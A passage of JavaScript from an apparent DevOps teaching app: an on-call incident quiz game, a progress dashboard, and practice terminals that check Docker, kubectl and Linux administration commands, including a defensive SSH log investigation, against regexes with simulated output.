 {tag:'SSH attack',err:'auth failed',icon:'key',alert:'Logs show 40 000 failed SSH logins a day from unknown IPs on port 22.',clue:'The security group allows SSH from 0.0.0.0/0 and passwords are enabled.',opts:['Allow even more ports','Limit SSH to your IP, use keys and turn off passwords','Share the password with the team'],ok:1,why:'Shrink who can reach port 22 and use key-based login. Fewer open doors means fewer attacks.'}
];
var GS=null,gtimer=null;
function shuffle(a){a=a.slice();for(var i=a.length-1;i>0;i--){var j=Math.floor(Math.random()*(i+1)),t=a[i];a[i]=a[j];a[j]=t}return a}
function hearts(n){var s='';for(var i=0;i<3;i++)s+='<span class="hp'+(i<n?'':' off')+'">♥</span>';return s}
function rankOf(r){return r>=10?'Incident commander':(r>=8?'Senior SRE':(r>=5?'Junior SRE':'Intern on call'))}

function drawIncident(inc,st){
  var o='',i,bad=st!=='ok';
  still=reduce||st==='keep';_pd=0;
  o+=pop(box(16,92,120,112,'bx pad',12)+ic('user',26,104,40,{k:0})+ic('user',76,104,40,{k:1})+ic('user',51,146,40,{k:2})+T(76,222,'users','lbl sm','middle'));
  for(i=0;i<3;i++){
    var ys=80+i*58,yc=ys+23,d='M136,148 C300,148 330,'+yc+' 440,'+yc;
    o+='<path d="'+d+'" class="ln'+(bad?' dead':'')+'"/>';
    if(!bad)o+=packet(d,2,i*0.6,'c-res');
    else o+='<path d="M268,'+(148+(yc-148)*0.5-7)+' l12,14 m0,-14 l-12,14" class="cross"/>';
    var g=box(440,ys,170,46,'bx '+(bad?'st-fail':'st-pass'),9)+ic('server',448,ys+5,36,{led:bad?'f-red':'f-res',blink:true})+T(492,ys+20,'web-'+(i+1),'lbl xs')+T(492,ys+36,bad?inc.err:'200 OK','lbl sm');
    if(bad&&!reduce)g='<g><animateTransform attributeName="transform" type="translate" values="0 0;-2 0;2 0;0 0" dur=".5s" begin="-'+(i*0.17).toFixed(2)+'s" repeatCount="indefinite"/>'+g+'</g>';
    o+=pop(g);
  }
  var badge=box(190,10,260,54,'bx '+(bad?'st-fail':'st-pass'),12)+ic(bad?inc.icon:'shield',200,17,40,{run:bad})+T(250,32,bad?'INCIDENT':'RESOLVED','lbl xs')+T(250,52,bad?inc.tag:'all green','lbl');
  if(bad&&!reduce)badge+='<rect x="185" y="5" width="270" height="64" rx="16" fill="none" stroke="var(--bad)" stroke-width="2.5"><animate attributeName="opacity" values=".9;.1;.9" dur="1s" repeatCount="indefinite"/></rect>';
  o+=pop(badge);
  return o;
}
function gameHud(){
  return '<span class="gk">ALERT '+(Math.min(GS.i+1,GS.deck.length))+' / '+GS.deck.length+'</span><span class="hearts" aria-label="'+GS.lives+' lives left">'+hearts(GS.lives)+'</span><span class="gk">SCORE <b>'+GS.score+'</b></span><span class="gk">STREAK <b>'+GS.streak+'</b></span>';
}
function gameHome(){
  clearInterval(gtimer);GS=null;
  var best=lsGet('best',0);
  $('#game').innerHTML=
    '<div class="ghome"><div class="gbig"><svg class="i" viewBox="0 0 48 48" width="72" height="72" stroke-width="2.6" aria-hidden="true"><g>'+ICONS.firewall({})+'</g></svg></div>'+
    '<div><h2>Incident Room</h2><p>You are on call. The pager goes off and something is broken in production. Choose the right first move before the timer runs out. You get 10 alerts and 3 lives. Faster correct answers score more, and a streak adds a bonus.</p>'+
    '<p class="gk">BEST SCORE <b>'+best+'</b> &nbsp;·&nbsp; PRESS 1, 2 OR 3 TO ANSWER</p>'+
    '<div class="nav"><button class="btn run" type="button" id="gstart">Start my shift</button></div></div></div>';
}
function gameStart(){
  GS={deck:shuffle(INC).slice(0,10),i:0,lives:3,score:0,streak:0,right:0,missed:[],state:'q'};
  gameRound();
}
function gameRound(){
  var inc=GS.deck[GS.i];
  GS.order=shuffle([0,1,2]);GS.t0=Date.now();GS.state='q';GS.limit=20;
  $('#game').innerHTML=
    '<div class="gtop" id="ghud">'+gameHud()+'</div>'+
    '<div class="gbar" aria-hidden="true"><i id="gbar"></i></div>'+
    '<section class="stage" aria-label="Production status"><div class="svgwrap"><svg id="gsvg" viewBox="0 0 640 250" role="img" aria-label="Users, servers and the current incident"></svg></div></section>'+
    '<div class="gcard"><div class="pager"><span class="gk">PAGER · <b id="gsec">20</b>s</span><strong>'+esc(inc.alert)+'</strong><span>'+esc(inc.clue)+'</span></div>'+
    '<p class="gk">WHAT IS YOUR FIRST MOVE?</p><div class="gopts">'+GS.order.map(function(j,k){return '<button class="opt" type="button" data-gopt="'+j+'"><kbd>'+(k+1)+'</kbd><span>'+esc(inc.opts[j])+'</span></button>'}).join('')+'</div>'+
    '<div id="gfb" aria-live="polite"></div></div>';
  $('#gsvg').innerHTML=drawIncident(inc,'bad');
  clearInterval(gtimer);
  gtimer=setInterval(function(){
    var left=GS.limit-(Date.now()-GS.t0)/1000,b=$('#gbar'),s=$('#gsec');
    if(!b){clearInterval(gtimer);return}
    b.style.width=Math.max(0,left/GS.limit*100)+'%';b.className=left<6?'low':'';
    if(s)s.textContent=Math.max(0,Math.ceil(left));
    if(left<=0)gameAnswer(-1);
  },100);
}
function gameAnswer(j){
  if(!GS||GS.state!=='q')return;
  clearInterval(gtimer);GS.state='a';
  var inc=GS.deck[GS.i],left=Math.max(0,GS.limit-(Date.now()-GS.t0)/1000),good=j===inc.ok,pts=0,msg;
  if(good){GS.streak++;GS.right++;pts=100+Math.round(left)*5+(GS.streak>1?(GS.streak-1)*25:0);GS.score+=pts;msg='Correct. +'+pts+' points'+(GS.streak>1?' (streak bonus included)':'')+'.'}
  else{GS.lives--;GS.streak=0;GS.missed.push(inc);msg=j<0?'Time is up. The incident ran on.':'Not the best first move.'}
  Array.prototype.forEach.call(document.querySelectorAll('.opt'),function(b){
    var v=parseInt(b.dataset.gopt,10);b.disabled=true;
    if(v===inc.ok)b.classList.add('good');else if(v===j)b.classList.add('wrong');
  });
  var over=GS.lives<=0||GS.i>=GS.deck.length-1;
  $('#gfb').innerHTML='<div class="fb '+(good?'ok':'bad')+'"><b>'+esc(msg)+'</b><p>'+esc(inc.why)+'</p></div><div class="nav"><button class="btn go" type="button" id="gnext"><span>'+(over?'See results':'Next alert')+'</span><span aria-hidden="true">→</span></button></div>';
  $('#ghud').innerHTML=gameHud();
  if(good)$('#gsvg').innerHTML=drawIncident(inc,'ok');
  var nb=$('#gnext');if(nb)nb.focus({preventScroll:false});
}
function gameNext(){
  if(GS.lives<=0||GS.i>=GS.deck.length-1){gameEnd();return}
  GS.i++;gameRound();
}
function gameEnd(){
  clearInterval(gtimer);
  var best=lsGet('best',0),isBest=GS.score>best;if(isBest)lsSet('best',GS.score);
  lsSet('last',GS.score);lsSet('shifts',lsGet('shifts',0)+1);setTimeout(renderDash,0);
  var conf='';
  if(GS.right>=8&&!reduce)for(var c=0;c<28;c++)conf+='<i class="cf" style="left:'+Math.round(Math.random()*100)+'%;animation-delay:'+(Math.random()*1.2).toFixed(2)+'s;background:var(--'+['req','res','slow','queue','bad'][c%5]+')"></i>';
  $('#game').innerHTML=
    '<div class="gres">'+conf+'<p class="gk">'+(GS.lives<=0?'PAGER DOWN · OUT OF LIVES':'SHIFT COMPLETE')+'</p><h2>'+rankOf(GS.right)+'</h2>'+
    '<div class="metrics"><div class="tile ok"><div class="k">Score</div><div class="v">'+GS.score+'</div></div><div class="tile ok"><div class="k">Fixed</div><div class="v">'+GS.right+' / '+(GS.i+1)+'</div></div><div class="tile'+(isBest?' ok':'')+'"><div class="k">Best</div><div class="v">'+Math.max(best,GS.score)+'</div></div></div>'+
    (isBest?'<p class="gk">NEW PERSONAL BEST</p>':'')+
    (GS.missed.length?'<div class="miss"><h3>Study these</h3><ul>'+GS.missed.map(function(m){return '<li><b>'+esc(m.tag)+'</b><span>'+esc(m.opts[m.ok])+'</span></li>'}).join('')+'</ul></div>':'<p>No misses. Clean shift.</p>')+
    '<div class="nav"><button class="btn run" type="button" id="gstart">Play again</button><button class="btn" type="button" data-lesson="kubernetes">Study Kubernetes</button><button class="btn" type="button" data-lesson="git">Back to lessons</button></div></div>';
}
function showGame(fromHash){
  clearTimers();hideLab();gameOn=true;
  $('.app').classList.add('gm');
  renderStatic();
  if(!GS||GS.state==='done')gameHome();
  if(!fromHash){try{history.replaceState(null,'','#game')}catch(e){location.hash='game'}}
}
function hideGame(){hideHome();hideLab();if(!gameOn)return;gameOn=false;clearInterval(gtimer);GS=null;$('.app').classList.remove('gm')}


/* ---------- order and grouping ---------- */
(function(){
  var groups={scaling:'Cloud',pipeline:'Delivery',kubernetes:'Containers'};
  LESSONS.forEach(function(L){if(groups[L.id])L.group=groups[L.id]});
  var order=['git','docker','kubernetes','ec2','s3','scaling','pipeline'];
  LESSONS.sort(function(a,b){return order.indexOf(a.id)-order.indexOf(b.id)});
})();

var seen=lsGet('seen',{});
function sceneNow(){var st=cur.steps[idx];return st.pg?cur.pg.scene(getPG(cur)):st.scene}
var lastVals={};
function renderStage(anim){
  var sc=sceneNow();
  still=reduce||!anim;_pd=0;
  var _b=cur.draw(sc);$('#svg').innerHTML=isoDefs()+'<g id="flr">'+isoFloor()+'</g><g id="scn">'+_b+'</g>';fitStage();clearTimeout(window._fit);window._fit=setTimeout(fitStage,1400);
  var ms=cur.metrics(sc);
  $('#metrics').innerHTML=ms.map(function(m){var key=cur.id+m[0],chg=lastVals[key]!==undefined&&lastVals[key]!==m[1];lastVals[key]=m[1];return '<div class="tile '+(m[2]==='n'?'':m[2])+(chg&&!reduce?' chg':'')+'"><div class="k">'+esc(m[0])+'</div><div class="v">'+esc(m[1])+'</div></div>'}).join('');
}
/* ---------- command-center dashboard: KPIs, progress, activity ---------- */
var LCOL=['#ff8a1f','#3f8fd0','#f2c744','#ff8a5b','#7fe0b4','#c58cff','#ff6fa5'];
function dayKey(d){var m=d.getMonth()+1,dd=d.getDate();return d.getFullYear()+'-'+(m<10?'0':'')+m+'-'+(dd<10?'0':'')+dd}
var act=lsGet('act',{});
function logAct(){var k=dayKey(new Date());act[k]=(act[k]||0)+1;lsSet('act',act)}
function streakDays(){var n=0,d=new Date();if(!act[dayKey(d)])d.setDate(d.getDate()-1);while(act[dayKey(d)]){n++;d.setDate(d.getDate()-1)}return n}
function donut(pct){
  var c=2*Math.PI*34;
  return '<svg class="donut" viewBox="0 0 92 92" width="92" height="92" role="img" aria-label="'+pct+' percent of steps visited"><circle cx="46" cy="46" r="34" fill="none" stroke="#16303a" stroke-width="9"/><circle cx="46" cy="46" r="34" fill="none" stroke="#ff8a1f" stroke-width="9" stroke-linecap="round" stroke-dasharray="'+(c*pct/100).toFixed(1)+' '+c.toFixed(1)+'" transform="rotate(-90 46 46)"/><text x="46" y="52" text-anchor="middle" class="dn">'+pct+'%</text></svg>';
}
function kpi(ic,label,val){return '<div class="kpi"><span class="ring">'+icSvg(ic,22)+'</span><div><small>'+label+'</small><b>'+val+'</b></div></div>'}
function renderDash(){
  var total=0,vis=0,done=0;
  LESSONS.forEach(function(L){var n=(seen[L.id]||[]).length;total+=L.steps.length;vis+=n;if(n>=L.steps.length)done++});
  var pct=total?Math.round(vis/total*100):0,best=lsGet('best',0),last=lsGet('last',0),shifts=lsGet('shifts',0);
  $('#kpis').innerHTML=kpi('layers','Lessons',LESSONS.length)+kpi('clipboard','Steps',total)+kpi('shield','Steps visited',vis+' <em>('+pct+'%)</em>')+kpi('cloud','AWS guides read',svcSeen.length+'/'+svcGuides().length)+kpi('clock','Day streak',streakDays());
  $('#progTop').innerHTML='<div class="ptop">'+donut(pct)+'<ul class="plg"><li><i style="background:#ff8a1f"></i>Visited <b>'+vis+'</b></li><li><i style="background:#16303a"></i>Remaining <b>'+(total-vis)+'</b></li><li><i style="background:#3f8fd0"></i>Lessons finished <b>'+done+'/'+LESSONS.length+'</b></li></ul></div>';
  $('#progList').innerHTML=LESSONS.map(function(L,k){
    var n=(seen[L.id]||[]).length,t=L.steps.length,pc=Math.round(n/t*100),col=LCOL[k%LCOL.length];
    return '<li><button class="prow'+(L===cur&&!gameOn?' on':'')+'" type="button" data-lesson="'+L.id+'"><span class="num" style="background:'+col+'">'+(k+1)+'</span><span class="nm">'+esc(L.name)+'</span><span class="val">'+n+'/'+t+'</span><span class="bar"><i style="width:'+pc+'%;background:'+col+'"></i></span></button></li>';
  }).join('');
  /* bottom panels */
  var days=[],i,d,mx=5,bars='';
  for(i=13;i>=0;i--){d=new Date();d.setDate(d.getDate()-i);var c=act[dayKey(d)]||0;days.push([d.getDate(),c]);if(c>mx)mx=c}
  days.forEach(function(x,k){
    var hh=Math.round(x[1]/mx*86),bx=14+k*22;
    bars+='<rect x="'+bx+'" y="'+(106-Math.max(hh,x[1]?3:0))+'" width="16" height="'+Math.max(hh,x[1]?3:0)+'" rx="3" fill="url(#ag)"><title>'+x[1]+' steps viewed</title></rect><text x="'+(bx+8)+'" y="122" text-anchor="middle" class="ax">'+x[0]+'</text>';
  });
  var act14=days.reduce(function(s,x){return s+x[1]},0);
  var gm={},go_=[];
  LESSONS.forEach(function(L){if(!gm[L.group]){gm[L.group]={n:0,t:0};go_.push(L.group)}gm[L.group].n+=(seen[L.id]||[]).length;gm[L.group].t+=L.steps.length});
  $('#bottom').innerHTML=
    '<section class="panel"><h3 class="ph">Study activity <small>(steps viewed per day, last 14 days)</small></h3><svg class="chart" viewBox="0 0 336 130" role="img" aria-label="Bar chart of steps viewed each day for the last 14 days. Total '+act14+'."><defs><linearGradient id="ag" x1="0" x2="0" y1="0" y2="1"><stop offset="0" stop-color="#ff8a1f"/><stop offset="1" stop-color="#0f6f66"/></linearGradient></defs><path d="M10 106h316" stroke="#1b3a42" stroke-width="1"/><path d="M10 62h316M10 20h316" stroke="#12303a" stroke-width="1" stroke-dasharray="3 5"/>'+bars+'</svg></section>'+
    '<section class="panel"><h3 class="ph">Skill areas <small>(steps visited)</small></h3><ul class="skills">'+go_.map(function(g,k){var o=gm[g],pc=Math.round(o.n/o.t*100);return '<li><span>'+esc(g)+'</span><b>'+o.n+'/'+o.t+'</b><span class="bar"><i style="width:'+pc+'%;background:'+LCOL[k%LCOL.length]+'"></i></span></li>'}).join('')+'</ul></section>'+
    '<section class="panel"><h3 class="ph">Incident Room <small>(on-call game)</small></h3><div class="grec"><div><small>Best</small><b>'+best+'</b></div><div><small>Last shift</small><b>'+last+'</b></div><div><small>Shifts played</small><b>'+shifts+'</b></div></div><div class="nav"><button class="btn run" type="button" data-game="1">'+(shifts?'Play again':'Start a shift')+'</button></div></section>';
}
function tick(){
  var d=new Date(),dn=['SUNDAY','MONDAY','TUESDAY','WEDNESDAY','THURSDAY','FRIDAY','SATURDAY'],pad=function(n){return n<10?'0'+n:n};
  if(!$('#clock'))return;$('#clock').textContent=d.getFullYear()+'.'+pad(d.getMonth()+1)+'.'+pad(d.getDate())+' '+dn[d.getDay()]+' '+pad(d.getHours())+':'+pad(d.getMinutes());
}
if($('#who'))$('#who').innerHTML=icSvg('user',20,{k:1})+'<span>Learner</span>';
tick();setInterval(tick,30000);



var SHORT={kubernetes:'Kubernetes',ec2:'EC2',s3:'S3',scaling:'Scaling',pipeline:'CI/CD'};
function renderNav2(){
  var mode=gameOn?'game':(labOn?'lab':(gpOn?'gp':''));
  $('#lessons').innerHTML=LESSONS.map(function(L){return '<button class="tab" type="button" data-lesson="'+L.id+'"'+(L===cur&&!mode?' aria-current="true"':'')+' title="'+esc(L.name)+'">'+icSvg(L.icon||'server',18)+'<span class="tl">'+esc(SHORT[L.id]||L.name)+'</span></button>'}).join('');
  var items=[['game','firewall','Incident Room'],['lab','gear','Build Lab'],['gp','commit','Git Practice']];
  $('#pMenu').innerHTML=items.map(function(i){return '<button type="button" data-'+i[0]+'="1"'+(mode===i[0]?' aria-current="true"':'')+'>'+icSvg(i[1],18)+i[2]+'</button>'}).join('');
  var pb=$('#pBtn');pb.setAttribute('aria-current',mode?'true':'false');
  var cn=items.filter(function(i){return i[0]===mode})[0];$('#pLab').textContent=cn?cn[2]:'Practice';
}
function renderTitle(){
  var sv=(seen[cur.id]||[]).length,n=cur.steps.length;
  $('#ltitle').innerHTML='<div class="lt-l"><span class="lt-ico">'+icSvg(cur.icon||'server',34)+'</span><div><h1>'+esc(cur.name)+'</h1><p>'+esc(cur.blurb)+'</p></div></div><div class="lt-r"><div class="row"><span>Step <b>'+(idx+1)+'</b> of '+n+'</span><span>'+sv+'/'+n+' visited</span></div><span class="pb"><i style="width:'+Math.round(sv/n*100)+'%"></i></span></div>';
}
document.addEventListener('click',function(e){
  var pb=$('#pBtn'),pm=$('#pMenu');if(!pb)return;
  var t=e.target.closest?e.target.closest('#pBtn'):null;
  if(t){var o=pm.hidden;pm.hidden=!o;pb.setAttribute('aria-expanded',o?'true':'false');return}
  if(!pm.hidden){pm.hidden=true;pb.setAttribute('aria-expanded','false')}
});
document.addEventListener('keydown',function(e){if(e.key==='Escape'){var pm=$('#pMenu');if(pm&&!pm.hidden){pm.hidden=true;$('#pBtn').setAttribute('aria-expanded','false');$('#pBtn').focus()}}});
var FIT={};
function fitStage(){
  var g=$('#scn'),sv=$('#svg');if(!g||!sv)return;var b;try{b=g.getBBox()}catch(e){return}
  if(!b||!b.width)return;
  var u=FIT[cur.id],x1=b.x,y1=b.y,x2=b.x+b.width,y2=b.y+b.height;
  if(u){x1=Math.min(x1,u[0]);y1=Math.min(y1,u[1]);x2=Math.max(x2,u[2]);y2=Math.max(y2,u[3])}
  FIT[cur.id]=[x1,y1,x2,y2];
  var w=x2-x1+34,h=y2-y1+26,cx=(x1+x2)/2,cy=(y1+y2)/2;
  if(w/h<1.5)w=h*1.5;if(w/h>2.2)h=w/2.2;
  sv.setAttribute('viewBox',(cx-w/2).toFixed(0)+' '+(cy-h/2).toFixed(0)+' '+w.toFixed(0)+' '+h.toFixed(0));
  var wr=sv.parentNode;if(wr&&wr.scrollWidth>wr.clientWidth)wr.scrollLeft=(wr.scrollWidth-wr.clientWidth)/2;
}
function renderStatic(){
  var _r=lsGet('resume',null),_cb=$('#contBtn');if(_cb){if(_r&&lessonById(_r.id)&&!hmOn){_cb.hidden=false;_cb.textContent='Continue';_cb.title='Continue: '+lessonById(_r.id).name}else _cb.hidden=true}
  renderNav2();
  renderTitle();
  $('#partsList').innerHTML=(cur.parts||[]).map(function(p,k){return '<li style="animation-delay:'+(k*50)+'ms">'+icSvg(p[0],42,p[1])+'<div><b>'+esc(p[2])+'</b><span>'+esc(p[3])+'</span></div></li>'}).join('');
  $('#legend').innerHTML=cur.legend.map(function(l){return '<li><i class="'+l[0]+'"></i>'+esc(l[1])+'</li>'}).join('');
  var sv=seen[cur.id]||[];
  renderDash();
  $('#stepper').innerHTML=cur.steps.map(function(s,i){
    return '<li class="'+(i===idx?'cur':(sv.indexOf(i)>-1?'seen':''))+'"><button type="button" data-step="'+i+'"'+(i===idx?' aria-current="step"':'')+'><span class="dot">'+(i+1)+'</span><span class="lab">'+esc(s.label)+'</span></button></li>';
  }).join('');
}

/* ---------- in-lesson practice terminals ---------- */
var TERMS={
 docker:{title:'Practice: Docker commands',tasks:[
  {q:'Build an image called app:1.0 from the current folder.',re:/^docker build\s+(-t\s+app:1\.0|--tag\s+app:1\.0)\s+\.$/,out:'[+] Building 12.4s (8/8) FINISHED\n => naming to docker.io/library/app:1.0',hint:'docker build -t app:1.0 .'},
  {q:'Run it in the background, publishing host port 8080 to container port 3000.',re:/^docker run\s+(-d\s+-p\s+8080:3000|-p\s+8080:3000\s+-d)\s+app:1\.0$/,out:'9f2c1b7a4e5d6c0b8a1f',hint:'docker run -d -p 8080:3000 app:1.0'},
  {q:'List the running containers.',re:/^docker ps$/,out:'CONTAINER ID   IMAGE     PORTS                    STATUS\n9f2c1b7a4e5d   app:1.0   0.0.0.0:8080->3000/tcp   Up 5 seconds',hint:'docker ps'},
  {q:'Show the logs of container 9f2c1b7a4e5d.',re:/^docker logs\s+9f2c1b7a4e5d?$/,out:'Server listening on port 3000',hint:'docker logs 9f2c1b7a4e5d'},
  {q:'Stop that container.',re:/^docker stop\s+9f2c1b7a4e5d?$/,out:'9f2c1b7a4e5d',hint:'docker stop 9f2c1b7a4e5d'}]},
 kubernetes:{title:'Practice: kubectl commands',tasks:[
  {q:'Create a Deployment named web from the nginx image.',re:/^kubectl create deployment web --image(=|\s)nginx$/,out:'deployment.apps/web created',hint:'kubectl create deployment web --image=nginx'},
  {q:'Scale it to 3 replicas.',re:/^kubectl scale deployment(\/|\s+)web\s+--replicas(=|\s)3$/,out:'deployment.apps/web scaled',hint:'kubectl scale deployment web --replicas=3'},
  {q:'List the pods.',re:/^kubectl get pods?$/,out:'NAME            READY   STATUS    RESTARTS\nweb-6d4c-abc12  1/1     Running   0\nweb-6d4c-def34  1/1     Running   0\nweb-6d4c-ghi56  1/1     Running   0',hint:'kubectl get pods'},
  {q:'Expose the deployment as a Service on port 80.',re:/^kubectl expose deployment web\s+--port(=|\s)80$/,out:'service/web exposed',hint:'kubectl expose deployment web --port=80'},
  {q:'Show details of pod web-6d4c-abc12.',re:/^kubectl describe pod web-6d4c-abc12$/,out:'Name: web-6d4c-abc12\nStatus: Running\nNode: node-1\nEvents: Pulled, Created, Started',hint:'kubectl describe pod web-6d4c-abc12'}]},
 linux:{title:'Practice: Linux commands',tasks:[
  {q:'Show the permissions and owner of report.txt in long format.',re:/^ls -l(a|h|ah|ha)? report\.txt$/,out:'-rw-r----- 1 alice devs 2048 Nov 26 10:12 report.txt',hint:'ls -l report.txt'},
  {q:'Make report.txt readable and writable by the owner only (mode 600).',re:/^chmod 600 report\.txt$/,out:'(no output means it worked)',hint:'chmod 600 report.txt'},
  {q:'Show which process is listening on port 8080.',re:/^(sudo )?(lsof -i :8080|ss -tulpn \| grep :8080)$/,out:'node  4121 www  TCP *:8080 (LISTEN)',hint:'lsof -i :8080'},
  {q:'Check the status of the nginx service.',re:/^systemctl status nginx$/,out:'nginx.service - A high performance web server\n   Active: active (running) since Thu 2026-11-26 09:00:12 UTC',hint:'systemctl status nginx'},
  {q:'Show the last 50 log lines for nginx.',re:/^(sudo )?journalctl -u nginx -n 50( --no-pager)?$/,out:'Nov 26 09:00:12 web1 systemd[1]: Started nginx.\nNov 26 09:14:03 web1 nginx[812]: GET /health 200',hint:'journalctl -u nginx -n 50'},
  {q:'Show free and used disk space in human-readable form.',re:/^df -h$/,out:'Filesystem  Size  Used Avail Use% Mounted on\n/dev/sda1    40G   31G  7.2G  82% /',hint:'df -h'}]},
 logs:{title:'Practice: investigate the attack',tasks:[
  {q:'Show the last 20 lines of /var/log/auth.log.',re:/^(sudo )?tail -n? ?20 \/var\/log\/auth\.log$/,out:'Nov 26 02:14:01 web1 sshd[3301]: Failed password for root from 203.0.113.7 port 51022 ssh2\nNov 26 02:14:02 web1 sshd[3303]: Failed password for admin from 203.0.113.7 port 51030 ssh2\nNov 26 02:14:04 web1 sshd[3307]: Accepted password for ubuntu from 203.0.113.7 port 51044 ssh2',hint:'tail -n 20 /var/log/auth.log'},
  {q:'Show only the lines containing "Failed password" in auth.log.',re:/^(sudo )?grep ("|\')?Failed password("|\')? (\/var\/log\/)?auth\.log$/,out:'Nov 26 02:14:01 web1 sshd[3301]: Failed password for root from 203.0.113.7\nNov 26 02:14:02 web1 sshd[3303]: Failed password for admin from 203.0.113.7\n... 211 lines',hint:'grep "Failed password" auth.log'},
  {q:'Count the failed passwords per source IP: grep Failed, take field 11 with awk, sort, uniq -c, then sort -nr (auth.log).',re:/^grep ("|\')?Failed("|\')? (\/var\/log\/)?auth\.log \| awk ("|\')\{print \$11\}("|\')? \| sort \| uniq -c \| sort -nr$/,out:'    211 203.0.113.7\n      3 198.51.100.4\n      1 192.0.2.9',hint:"grep Failed auth.log | awk '{print $11}' | sort | uniq -c | sort -nr"},
  {q:'Check whether any login was accepted: grep for "Accepted" in auth.log.',re:/^(sudo )?grep ("|\')?Accepted("|\')? (\/var\/log\/)?auth\.log$/,out:'Nov 26 02:14:04 web1 sshd[3307]: Accepted password for ubuntu from 203.0.113.7',hint:'grep Accepted auth.log'},
  {q:'Block 203.0.113.7 with ufw (deny from that address).',re:/^(sudo )?ufw deny from 203\.0\.113\.7( to any)?$/,out:'Rule added',hint:'sudo ufw deny from 203.0.113.7'},
  {q:'Show who is logged in right now.',re:/^(w|who)$/,out:'ubuntu   pts/1   203.0.113.7   02:14   (still connected)',hint:'who'}]},
 files:{title:'Practice: files, permissions and disks',tasks:[
  {q:'List all files in /etc/ssh in long format, including hidden ones.',re:/^ls -la ?\/etc\/ssh\/?$|^ls -al ?\/etc\/ssh\/?$/,out:'drwxr-xr-x  4 root root 4096 Nov 20 09:12 .\n-rw-r--r--  1 root root 1649 Nov 20 09:12 sshd_config\n-rw-------  1 root root  411 Nov 20 09:10 ssh_host_ed25519_key',hint:'ls -la /etc/ssh'},
  {q:'Make report.txt readable and writable by the owner, readable by the group and closed to others.',re:/^chmod 640 report\.txt$/,out:'(no output means success) -rw-r----- 1 athul devs 2048 report.txt',hint:'chmod 640 report.txt'},
  {q:'Create a symbolic link named logs that points to /var/log/nginx.',re:/^ln -s \/var\/log\/nginx logs$/,out:'logs -> /var/log/nginx',hint:'ln -s /var/log/nginx logs'},
  {q:'Show the inode, links and timestamps of report.txt.',re:/^stat report\.txt$/,out:'  File: report.txt\n  Size: 2048   Blocks: 8   IO Block: 4096 regular file\nInode: 5521   Links: 1\nAccess: (0640/-rw-r-----)  Uid: (1000/athul)  Gid: (1001/devs)',hint:'stat report.txt'},
  {q:'Show inode usage for each filesystem.',re:/^df -i$/,out:'Filesystem     Inodes  IUsed   IFree IUse% Mounted on\n/dev/sda2     6553600 6553600       0  100% /var',hint:'df -i'},
  {q:'Find files larger than 100 MB under /var.',re:/^(sudo )?find \/var -type f -size \+100M( 2>\/dev\/null)?$/,out:'/var/log/app/debug.log\n/var/lib/docker/overlay2/ab12/diff/dump.bin',hint:'find /var -type f -size +100M'},
  {q:'Show disks, partitions, filesystem types and UUIDs.',re:/^lsblk -f$/,out:'NAME   FSTYPE FSVER LABEL UUID                                 MOUNTPOINT\nsda\n└─sda2 ext4   1.0         3f2c-9b1d-...                        /\nsdb\n└─sdb1 xfs                a81e-44c0-...                        /data',hint:'lsblk -f'}]},
 fhs:{title:'Practice: explore the folders',tasks:[
  {q:'List the top-level folders of the tree.',re:/^ls( -[a-zA-Z]+)? ?\/$/,out:'bin  boot  dev  etc  home  lib  lost+found  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var',hint:'ls /'},
  {q:'Show which distribution and version this is (the file in /etc).',re:/^cat \/etc\/os-release$/,out:'PRETTY_NAME="Ubuntu 24.04 LTS"\nNAME="Ubuntu"\nVERSION_ID="24.04"',hint:'cat /etc/os-release'},
  {q:'List the log folder.',re:/^ls( -[a-zA-Z]+)? ?\/var\/log\/?$/,out:'auth.log  dpkg.log  kern.log  journal/  nginx/  syslog  wtmp  btmp',hint:'ls /var/log'},
  {q:'Show the first lines of the kernel memory file.',re:/^(cat \/proc\/meminfo \| head( -n? ?\d+)?|head( -n? ?\d+)? \/proc\/meminfo)$/,out:'MemTotal:        8023456 kB\nMemFree:         1203344 kB\nMemAvailable:    5012280 kB',hint:'head /proc/meminfo'},
  {q:'Inspect the null device in long format.',re:/^ls -l \/dev\/null$/,out:'crw-rw-rw- 1 root root 1, 3 Dec  1 08:00 /dev/null',hint:'ls -l /dev/null'},
  {q:'Find the biggest folders directly under /var (sizes sorted, last lines).',re:/^(sudo )?du -xh \/var --max-depth=1( 2>\/dev\/null)?( \| sort -h( \| tail( -n? ?\d+)?)?)?$/,out:'182M\t/var/cache\n2.1G\t/var/lib\n6.4G\t/var/log\n9.0G\t/var',hint:'sudo du -xh /var --max-depth=1 | sort -h | tail'},
  {q:'Show what program process 1 really runs (the link in /proc).',re:/^(sudo )?ls -l \/proc\/(1|self)\/exe$/,out:'lrwxrwxrwx 1 root root 0 Dec 1 08:00 /proc/1/exe -> /usr/lib/systemd/systemd',hint:'sudo ls -l /proc/1/exe'}]},
 perms:{title:'Practice: permissions',tasks:[
  {q:'Show the owner, group and mode of report.txt.',re:/^ls -l report\.txt$/,out:'-rw-r----- 1 athul devs 2048 Dec  1 09:30 report.txt',hint:'ls -l report.txt'},
  {q:'Make deploy.sh executable for its owner only.',re:/^chmod u\+x deploy\.sh$/,out:'(no output) -rwxr--r-- 1 athul athul 312 deploy.sh',hint:'chmod u+x deploy.sh'},
  {q:'Make the private key owner-read-write only so SSH accepts it.',re:/^chmod 600 (~|\$HOME|\/home\/athul)\/\.ssh\/id_ed25519$/,out:'(no output) -rw------- 1 athul athul 411 id_ed25519',hint:'chmod 600 ~/.ssh/id_ed25519'},
  {q:'Set owner alice and group devs on report.txt.',re:/^sudo chown alice:devs report\.txt$/,out:'(no output) -rw-r----- 1 alice devs 2048 report.txt',hint:'sudo chown alice:devs report.txt'},
  {q:'Set a stricter default so new files are private (umask 077).',re:/^umask 0?077$/,out:'(no output) New files will be 600 and folders 700 in this shell.',hint:'umask 077'},
  {q:'Give user bob read access to report.txt with an ACL.',re:/^(sudo )?setfacl -m u:bob:r(--)? report\.txt$/,out:'(no output) ls -l now shows a + after the mode.',hint:'setfacl -m u:bob:r report.txt'},
  {q:'Make /srv/shared a group folder where new files inherit the group.',re:/^(sudo )?chmod 2770 \/srv\/shared$/,out:'(no output) drwxrws--- 2 root devs 4096 /srv/shared',hint:'sudo chmod 2770 /srv/shared'},
  {q:'List all SUID files on the system.',re:/^(sudo )?find \/ (-xdev )?-perm -4000 -type f( 2>\/dev\/null)?$/,out:'/usr/bin/passwd\n/usr/bin/sudo\n/usr/bin/su\n/usr/bin/mount',hint:'sudo find / -perm -4000 -type f 2>/dev/null'},
